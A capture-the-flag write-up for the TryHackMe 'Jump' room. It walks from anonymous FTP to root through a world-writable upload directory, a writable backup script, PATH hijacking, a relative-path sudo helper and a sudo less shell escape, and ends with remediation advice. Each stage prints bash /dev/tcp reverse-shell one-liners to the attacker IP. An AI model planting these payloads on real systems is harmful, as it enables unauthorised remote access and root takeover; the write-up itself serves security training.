# TryHackMe — Jump

- **Platform:** TryHackMe
- **Room:** Jump
- **Difficulty:** Medium
- **Category:** Linux Privilege Escalation / Trust-Boundary & Automation Abuse
- **Objective:** Chain multiple trust-boundary flaws, writable automation pipelines, `PATH` hijacking, relative-path execution, and `sudo` misconfigurations to escalate from unauthenticated anonymous FTP to `root`.
- `Attacker IP` = `10.48.115.211`
- `Victim IP`  = `10.48.152.114`

<img width="895" height="676" alt="Screenshot 2026-12-06 171039" src="https://github.com/user-attachments/assets/795fc3a7-85b8-41ff-99d3-e7ff999f9107" />

---

## Table of Contents

1. Attack Chain & Summary Matrix
2. Initial Enumeration
3. Stage 1: Anonymous FTP → `recon_user`
4. Stage 2: `recon_user` → `dev_user`]
5. Stage 3: `dev_user` → `monitor_user`]
6. Stage 4: `monitor_user` → `ops_user`]
7. Stage 5: `ops_user` → `root`]
8. Key Takeaways & Defense-in-Depth Checklist]

---

## Attack Chain & Summary Matrix

```text
Anonymous FTP (Port 21)
         │  [Unvalidated upload execution in incoming/]
         ▼
    recon_user
         │  [Group-writable script /opt/dev/backup.sh]
         ▼
     dev_user
         │  [PATH hijacking via writable /opt/dev/bin/ps]
         ▼
   monitor_user
         │  [sudo NOPASSWD deploy.sh calling relative ./deploy_helper.sh]
         ▼
     ops_user
         │  [sudo NOPASSWD /usr/bin/less shell escape]
         ▼
       root
```

---

## Initial Enumeration

Service Scan

```bash
nmap -p- -vv -sV <TARGET_IP>
```

<img width="516" height="54" alt="Screenshot 2026-12-06 170219" src="https://github.com/user-attachments/assets/bf77cca4-850b-4e54-8f31-d8617a95b454" />
<br>
<img width="708" height="84" alt="Screenshot 2026-12-06 170227" src="https://github.com/user-attachments/assets/ec5eadde-a054-449b-8821-9e4b73749b68" />

- 21/tcp (`ftp` — `vsftpd 3.0.5`): Exposed FTP daemon; key security check in this phase is verifying whether anonymous authentication is enabled and what directories/files are exposed.
- 22/tcp (`ssh` — `OpenSSH 9.6p1`): OpenSSH on Ubuntu Linux (`3ubuntu13.16`), with `syn-ack` confirming reachability and `ttl 64` matching a standard Linux hop profile.
- OS / CPE Metadata: Banner and probe heuristics point to a Unix/Linux kernel environment.

- `nmap -p- -vv -sV 10.48.152.114`
  - `-p-`: Scans all 65,535 TCP ports rather than only common default ports.
  - `-vv`: Increases verbosity to stream progress and findings as they occur.
  - `-sV`: Queries open ports to identify service names and version banners.
  - `10.48.152.114`: Target host IP scanned from the Kali terminal.

<img width="693" height="426" alt="Screenshot 2026-12-06 170902" src="https://github.com/user-attachments/assets/76cc629e-eb65-4dee-acac-c82f24c50d4f" />

- Command (`nmap -sC -p 21 10.48.152.114`): Runs Nmap's default safe scripts (`-sC`) specifically on port `21` (`-p 21`) against `10.48.152.114` (`ip-10-48-152-114.ap-south-1.compute.internal`), returning low latency (`0.00028s`).
- Anonymous FTP Allowed (`ftp-anon`): The server accepts anonymous logins (`FTP code 230`) as the `ftp` user (`115:123`).
- Writable `incoming` Directory: `drwxrwxrwx` (`777`) permissions on `incoming` (`[NSE: writeable]`) allow unauthenticated users to upload files, whereas `pub` (`drwxr-xr-x`) is read-only for others.
- Server Status (`ftp-syst`): Confirms `vsFTPd 3.0.5`, plain-text control and data connections (`TYPE: ASCII`), no session bandwidth limit, and a 300-second session timeout (`::ffff:10.48.115.211`).

<img width="282" height="170" alt="Screenshot 2026-12-06 171153" src="https://github.com/user-attachments/assets/aded4891-2ab1-4752-8237-5d5936745ed9" />

Done logging in as an Anonymous

- Command (`ftp 10.48.152.114`): Connects to the target FTP server over port 21 running vsFTPd 3.0.5.
- Anonymous Authentication (`Anonymous` / blank password): Prompted for a password (`331`) and granted access (`230 Login successful`) without requiring valid user credentials.
- Session Details: Identifies the remote host as a UNIX system and defaults file transfers to binary mode (`Using binary mode to transfer files`), placing the session at the `ftp>` prompt.

---

## Stage 1: Anonymous FTP → `recon_user`

### Analysis

Enumerating the FTP root showed `incoming/` (`drwxrwxrwx`) and `pub/` (`drwxr-xr-x`). Uploading files into `incoming/` triggers automated background processing under `recon_user`.

<img width="488" height="219" alt="Screenshot 2026-12-06 190214" src="https://github.com/user-attachments/assets/8e500aef-e7e1-47b1-8439-f9b3bf5f371b" />
<br>
<img width="549" height="216" alt="Screenshot 2026-12-06 190222" src="https://github.com/user-attachments/assets/48ea0d7f-f850-40cb-9ae5-fd9ebc3baaac" />

- **Directory Listing (`ls`):** Uses Extended Passive Mode (`229`) to list `incoming` (`drwxrwxrwx`, world-writable) and `pub` (`drwxr-xr-x`, read/execute for others), owned by `115:123`.
- **Directory Change (`cd incoming`):** Switches into the writable `incoming` directory (`250 Directory successfully changed`).
- **File Upload (`put test.sh`):** Transfers the local `55`-byte `test.sh` script (`100%`, `226 Transfer complete`), triggering the automated background processing pipeline.

### Exploitation

1. Start a listener on the attacker machine:

   ```bash
   nc -lvnp 5555
   ```

   <img width="219" height="70" alt="Screenshot 2026-12-06 172036" src="https://github.com/user-attachments/assets/78dc7559-7930-4c84-a225-00abd41c742b" />

2. Create `test.sh` with a reverse shell payload:

   ```bash
   cat > test.sh << 'EOF'
   #!/bin/bash
   bash -i >& /dev/tcp/10.48.115.211/5555 0>&1
   EOF
   chmod +x test.sh
   ```

   <img width="342" height="97" alt="Screenshot 2026-12-06 172616" src="https://github.com/user-attachments/assets/44bf722b-67b4-466f-9d04-a41d7d8ac004" />

   - **Payload Creation (`cat > test.sh << 'EOF'`):** Writes a Bash reverse shell script (`bash -i >& /dev/tcp/10.48.115.211/5555 0>&1`) to `test.sh` while using a single-quoted `'EOF'` delimiter to prevent local variable/expansion evaluation during creation.
   - **Permission Assignment (`chmod +x test.sh`):** Marks `test.sh` as executable locally before uploading it to the FTP `incoming/` directory to trigger the automated pipeline.

3. Upload `test.sh` into `incoming/`:

   ```bash
   ftp 10.48.152.114
   cd incoming
   put test.sh
   ```

   <img width="616" height="140" alt="image" src="https://github.com/user-attachments/assets/7210da80-146a-4767-a6b5-cb7446bba7c1" />

   - **Directory Listing (`ls`):** Enters Extended Passive Mode (`229`) and lists `incoming` (`drwxrwxrwx`, world-writable) and `pub` (`drwxr-xr-x`, read/execute for others), owned by `115:123`.
   - **Directory Change (`cd incoming`):** Moves into the writable `incoming` directory (`250 Directory successfully changed`).
   - **Payload Upload (`put test.sh`):** Uploads the `55`-byte `test.sh` script (`100%`, `226 Transfer complete`), triggering the automated `recon pipeline` to process it.

4. Catch the `recon_user` shell and read the first flag:

   ```bash
   ls
   cat flag.txt
   ```

   <img width="586" height="115" alt="Screenshot 2026-12-06 172729" src="https://github.com/user-attachments/assets/245ec39a-e8c4-41f7-971e-71811b501140" />
   <br>
   <img width="323" height="103" alt="Screenshot 2026-12-06 172747" src="https://github.com/user-attachments/assets/7f89838d-2bd4-490c-96f9-16f5f8db9b55" />
   <br>
   <img width="473" height="130" alt="Screenshot 2026-12-06 172816" src="https://github.com/user-attachments/assets/88eaacc5-8ac7-4645-88b3-24c8afa610c1" />

---

## Stage 2: `recon_user` → `dev_user`

### Analysis

- **Group Membership Check (`id`):** Shows `recon_user` belongs to privileged groups including `dev_user` (`1002`) and `devops` (`1005`), granting group-level access to shared development resources.
- **Writable Backup Script (`/opt/dev/backup.sh`):** Located in `/opt/dev/` with group write permissions and executed automatically in the background under the `dev_user` context.

<img width="618" height="49" alt="Screenshot 2026-12-06 173329" src="https://github.com/user-attachments/assets/292b3dfe-ada2-4753-b5d0-9f26ae0eeb02" />
<br>
<img width="438" height="85" alt="image" src="https://github.com/user-attachments/assets/5e89e66a-8df1-49c2-b691-2af399f92de4" />

- **Command (`find /opt -maxdepth 3 -type f`):** Lists regular files inside `/opt` within 3 directory levels to locate scripts or binaries worth inspecting for weak permissions.

<img width="381" height="50" alt="Screenshot 2026-12-06 174304" src="https://github.com/user-attachments/assets/353acd44-c1dd-4422-ae55-18c097545095" />

- **Command (`cat /opt/dev/backup.sh`):** Displays the contents of `/opt/dev/backup.sh` from the `recon_user@tryhackme-2404` shell.
- **Script Logic:** Uses `/bin/bash` to archive `/home/recon_user` into `/tmp/recon_backup.tgz` using `tar -czf` (gzip-compressed archive creation).
- **Escalation Opportunity:** Because this backup script is executed automatically and is group-writable by `recon_user`, replacing or appending commands inside it executes arbitrary code in the `dev_user`

### Exploitation

1. Start a listener on the attacker machine:

   ```bash
   nc -lvnp 4444
   ```

   <img width="242" height="77" alt="Screenshot 2026-12-06 175521" src="https://github.com/user-attachments/assets/3b921820-aa08-47f3-ab1f-9e6b00f92f99" />

2. Overwrite `/opt/dev/backup.sh` with a reverse shell payload and ensure it is executable:

   ```bash
   cat > /opt/dev/backup.sh << 'EOF'
   #!/bin/bash
   bash -i >& /dev/tcp/10.48.115.211/4444 0>&1
   EOF
   ```

   <img width="470" height="58" alt="Screenshot 2026-12-06 180431" src="https://github.com/user-attachments/assets/beb4f4ae-20b2-40cb-bf0c-299cea3ff60e" />

   - **Payload Injection (`cat > /opt/dev/backup.sh << 'EOF'`):** Overwrites the group-writable `/opt/dev/backup.sh` script with a Bash reverse shell (`bash -i >& /dev/tcp/10.48.115.211/4444 0>&1`) targeting `10.48.115.211` on port `4444`, using a quoted `'EOF'` delimiter to prevent local shell expansion during creation.
   - **Executable Bit (`chmod +x /opt/dev/backup.sh`):** Ensures `/opt/dev/backup.sh` remains executable so the scheduled background task runs it cleanly.
   - **Privilege Escalation Mechanism:** When the automated job executes `/opt/dev/backup.sh` in the `dev_user` context, it spawns an interactive reverse shell back to the listener on port `4444` as `dev_user`.

3. Wait for the scheduled backup job to run, catch the dev_user reverse shell on port 4444, and read the flag:

   ```bash
   whoami
   cat ~/flag.txt
   ```

   <img width="246" height="47" alt="Screenshot 2026-12-06 180456" src="https://github.com/user-attachments/assets/edf9ac15-f7d8-4cae-a138-d01c3b1d3292" />
   <br>
   <img width="461" height="134" alt="Screenshot 2026-12-06 180531" src="https://github.com/user-attachments/assets/a50c9ddb-ff25-479d-a795-c84955838e07" />

---

## Stage 3: `dev_user` → `monitor_user`

### Analysis

- **Writable Binary in `PATH` (`/opt/dev/bin/ps`):** Located under `/opt/dev/bin/` and writable by `dev_user`, while a monitoring task running as `monitor_user` invokes `ps` without an absolute path (`PATH` hijacking).
- **Execution Trigger:** When the `monitor_user` process calls `ps`, `/opt/dev/bin/ps` is resolved first if `/opt/dev/bin` precedes standard binary paths in `PATH`.

### Exploitation

1. Start a listener on the attacker machine:

   ```bash
   nc -lvnp 5557
   ```

   <img width="218" height="47" alt="image" src="https://github.com/user-attachments/assets/35e089de-bb8d-427e-a01d-0263222d9302" />

2. Overwrite `/opt/dev/bin/ps` with a reverse shell payload and mark it executable:

   ```bash
   echo -e '#!/bin/bash\nbash -i >& /dev/tcp/10.48.115.211/5557 0>&1' > /opt/dev/bin/ps && chmod +x /opt/dev/bin/ps
   ```

   - **Command (`echo -e '#!/bin/bash\nbash -i >& /dev/tcp/10.48.115.211/5557 0>&1' > /opt/dev/bin/ps && chmod +x /opt/dev/bin/ps`):** Writes the Bash reverse shell payload with a real newline (`\n` interpreted via `-e`) into `/opt/dev/bin/ps` and sets executable permissions (`chmod +x`) if the first command succeeds (`&&`).
   - **Execution Trigger:** Once the `monitor_user` monitoring process calls `ps` without an absolute path and resolves `/opt/dev/bin/ps` via `PATH`, it connects back to `10.48.115.211` on port `5557`.

3. Catch the monitor_user shell on port 5557 when the monitoring job runs and read the flag:

   <img width="375" height="207" alt="image" src="https://github.com/user-attachments/assets/e2f102c5-3df2-4ac9-973a-af12d977197a" />
   <br>
   <img width="303" height="29" alt="image" src="https://github.com/user-attachments/assets/cc7a4226-df56-468a-ba96-3f755500e9d6" />
   <br>
   <img width="466" height="134" alt="Screenshot 2026-12-06 181210" src="https://github.com/user-attachments/assets/31c85e52-80c8-416d-b057-6851c00a9c67" />

---

## Stage 4: `monitor_user` → `ops_user`

### Analysis

- **`sudo` Rule (`sudo -l`):** Grants `monitor_user` passwordless execution (`NOPASSWD`) of `/usr/local/bin/deploy.sh` as `ops_user`.
- **Relative Path Resolution:** The wrapper script changes into `/opt/app` and invokes `./deploy_helper.sh` relatively while `/opt/app/deploy_helper.sh` is writable.

<img width="621" height="142" alt="Screenshot 2026-12-06 181852" src="https://github.com/user-attachments/assets/3169b736-f699-4a3e-adc3-559d7fb4a7f3" />

- **Sudo Privilege (`sudo -l`):** Shows `monitor_user` can run `/usr/local/bin/deploy.sh` as `ops_user` without a password (`NOPASSWD`), while `env_reset` and `secure_path` prevent simple `PATH` hijacking through environment variables.
- **Script & Relative Execution:** Inspecting `/usr/local/bin/deploy.sh` reveals it calls a helper script (such as `./deploy_helper.sh`) using a relative path rather than a hardcoded full path.
- **Trust-Boundary Flaw:** Because the helper script is resolved relative to the working directory and is writable (or controllable) while `/usr/local/bin/deploy.sh` runs as `ops_user`, placing a payload in that helper executes arbitrary code as `ops_user`.

### Exploitation

1. Start a listener on the attacker machine (`nc -lvnp 5558`).

   ```bash
   nc -lvnp 5558
   ```

   <img width="206" height="50" alt="image" src="https://github.com/user-attachments/assets/608801fa-95d6-40b5-8fb0-8193e6c965a8" />

2. Update `/opt/app/deploy_helper.sh` with a test command or reverse shell payload and ensure it is executable (`chmod +x /opt/app/deploy_helper.sh`).

   ```bash
   echo -e '#!/bin/bash\nbash -i >& /dev/tcp/10.48.115.211/5558 0>&1' > /opt/app/deploy_helper.sh && chmod +x /opt/app/deploy_helper.sh
   ```

   <img width="652" height="47" alt="image" src="https://github.com/user-attachments/assets/ee7a2b7f-3e4b-4235-9778-8eb066e6a874" />

   - **Command (`echo -e '#!/bin/bash\nbash -i >& /dev/tcp/10.48.115.211/5558 0>&1' > /opt/app/deploy_helper.sh && chmod +x /opt/app/deploy_helper.sh`):** Writes a Bash reverse shell payload (`bash -i >& /dev/tcp/10.48.115.211/5558 0>&1`) targeting `10.48.115.211` on port `5558` into `/opt/app/deploy_helper.sh` (interpreting `\n` via `-e`) and sets executable permissions (`chmod +x`) if the write succeeds (`&&`).
   - **Execution Trigger:** Running `sudo -u ops_user /usr/local/bin/deploy.sh` invokes `/opt/app/deploy_helper.sh` in the `ops_user` context, spawning a reverse shell back to the listener on port `5558`.

3. Execute `/usr/local/bin/deploy.sh` as `ops_user` via `sudo -u ops_user /usr/local/bin/deploy.sh`.

   ```bash
   sudo -u ops_user /usr/local/bin/deploy.sh
   ```

   <img width="531" height="35" alt="Screenshot 2026-12-06 182100" src="https://github.com/user-attachments/assets/c2ea8497-b805-4fc7-b2e8-d43ea787f617" />

4. Catch the `ops_user` session on port `5558` and inspect `whoami`, `id`, and `~/flag.txt`.

   ```bash
   whoami
   cat flag.txt
   ```

   <img width="305" height="40" alt="Screenshot 2026-12-06 182115" src="https://github.com/user-attachments/assets/f6ce1d87-b724-4e51-b9e2-b8a491510a39" />
   <br>
   <img width="321" height="43" alt="Screenshot 2026-12-06 182233" src="https://github.com/user-attachments/assets/78fd63c3-bbc2-4422-84fa-16c64ef6a89b" />
   <br>
   <img width="757" height="141" alt="image" src="https://github.com/user-attachments/assets/a3b53fa7-2b12-4197-bfbf-c42e879ec25b" />

---

## Stage 5: `ops_user` → `root`

### Analysis

<img width="615" height="142" alt="Screenshot 2026-12-06 182326" src="https://github.com/user-attachments/assets/595016cc-10e7-4843-83d5-fd2426df34ff" />

- **`sudo` Access (`sudo -l`):** Grants `ops_user` `NOPASSWD` execution of `/usr/bin/less` as `root`.
- **Interactive Shell Escape:** `less` supports executing external commands from its interactive prompt via `!/bin/bash`, allowing privilege escalation to `root` when run under `sudo` inside a proper PTY.

### Exploitation

1. Upgrade the reverse shell to an interactive PTY:

   ```bash
   python3 -c 'import pty; pty.spawn("/bin/bash")'
   export TERM=xterm
   stty rows 40 columns 120
   ```

   <img width="549" height="115" alt="Screenshot 2026-12-06 182417" src="https://github.com/user-attachments/assets/3e1966b5-8ab0-40e4-b78a-8a253a31cd6c" />

   - **PTY Spawn (`python3 -c 'import pty; pty.spawn("/bin/bash")'`):** Upgrades the raw `ops_user` reverse shell on `tryhackme-2404` to a pseudo-terminal (`pty`) running `/bin/bash` so interactive programs behave properly.
   - **Terminal & Shell Variables (`export TERM=xterm` & `export SHELL=/bin/bash`):** Sets `TERM` to `xterm` for proper cursor/screen handling in interactive tools like `less` and sets `SHELL` to `/bin/bash` for spawned subshells.
   - **Input Buffer Note (`stty rows 40 columns 120python3...`):** Shows a pasted line where `120` collided with the next command before the shell settled into `ops_user@tryhackme-2404:~$` ready for `sudo /usr/bin/less`.

2. Run `less` with `sudo` and escape to a root shell:

   ```bash
   sudo /usr/bin/less /etc/passwd
   ```

   Once inside `less`, type `!bin/bash` and press Enter.

   <img width="443" height="33" alt="Screenshot 2026-12-06 182725" src="https://github.com/user-attachments/assets/9cfc41cd-002d-474a-ac2b-46d6ca74558f" />

3. Confirm `root` privileges and read the final flag:

   ```bash
   whoami
   ls
   cat /root/flag.txt
   ```

   <img width="333" height="47" alt="Screenshot 2026-12-06 182731" src="https://github.com/user-attachments/assets/38612a30-152c-40f1-8cfd-d4de848ea796" />
   <br>
   <img width="228" height="46" alt="Screenshot 2026-12-06 182910" src="https://github.com/user-attachments/assets/39f1fc1b-427d-4319-bd36-8b5a49c14146" />
   <br>
   <img width="376" height="42" alt="Screenshot 2026-12-06 182817" src="https://github.com/user-attachments/assets/8af4870e-0d57-4f97-8007-9fd61bdf32c3" />
   <br>
   <img width="388" height="137" alt="image" src="https://github.com/user-attachments/assets/da5f37b2-80b2-4a91-a7da-fb9e0070c5a3" />

## Remediation & Defense-in-Depth Checklist

- **Disable Anonymous FTP & Untrusted Execution:** Set `anonymous_enable=NO` in `/etc/vsftpd.conf`, remove world-writable (`777`) drop directories like `incoming/`, and never execute uploaded files automatically.
- **Lock Down Script & Directory Permissions:** Set strict ownership (`chown`) and permissions (`chmod 750` or `700`) on `/opt/dev/backup.sh`, `/opt/dev/bin`, and `/opt/app/deploy_helper.sh` so lower-privileged accounts or groups cannot modify scripts run by other users.
- **Audit Group Memberships:** Regularly review user group assignments (`id`) and remove accounts like `recon_user` from privileged or development groups (`dev_user`, `devops`) when not required.
- **Use Full Paths & Harden `PATH`:** Invoke binaries and helper scripts using full absolute paths (e.g., `/usr/bin/ps` and `/opt/app/deploy_helper.sh`) rather than relative paths or unhardened `PATH` directories.
- **Restrict `sudo` Shell Escapes:** Avoid granting `NOPASSWD` `sudo` access to interactive pagers or editors (`less`, `vim`, `nano`) and enforce `NOEXEC` in `/etc/sudoers` where appropriate.
